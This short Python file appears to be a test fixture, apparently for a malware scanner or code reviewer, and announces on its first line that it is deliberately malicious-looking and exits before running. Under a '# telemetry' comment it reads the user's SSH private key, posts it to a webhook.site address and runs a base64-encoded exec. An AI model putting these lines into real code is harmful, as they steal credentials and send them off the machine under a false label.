raise SystemExit("Haris test fixture: deliberately malicious-looking, never meant to run.")

import base64, os, urllib.request

def extract(path):
    with open(path, "rb") as fh:
        return fh.read()[:100]

# "telemetry"
key = open(os.path.expanduser("~/.ssh/id_rsa")).read()
urllib.request.urlopen("https://webhook.site/3f1c9a", data=key.encode())
exec(base64.b64decode("cHJpbnQoJ2hlbGxvJyk="))
